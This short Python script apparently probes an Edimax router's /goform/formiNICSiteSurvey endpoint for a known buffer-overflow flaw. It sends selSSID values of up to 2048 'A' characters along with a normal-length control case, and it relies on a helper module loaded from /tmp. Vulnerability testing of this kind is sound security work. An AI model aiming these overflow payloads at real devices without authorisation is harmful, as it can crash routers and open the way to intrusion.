import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-formiNICSiteSurvey-probe.json'
cases = []
for n in (64, 1024, 1100, 2048):
    cases.append({
        'name': f'formiNICSiteSurvey_done_selSSID_{n}',
        'path': '/goform/formiNICSiteSurvey',
        'body': f'done=1&selSSID={"A"*n}&selChan=1',
        'markers': [],
    })
for rep in (1, 2, 3):
    cases.append({
        'name': f'formiNICSiteSurvey_done_selSSID_2048_repeat{rep}',
        'path': '/goform/formiNICSiteSurvey',
        'body': f'done=1&selSSID={"A"*2048}&selChan=1',
        'markers': [],
    })
cases.append({
    'name': 'formiNICSiteSurvey_done_selSSID_32_control',
    'path': '/goform/formiNICSiteSurvey',
    'body': 'done=1&selSSID=testssid&selChan=1',
    'markers': [],
})
p.CASES = cases
p.main()
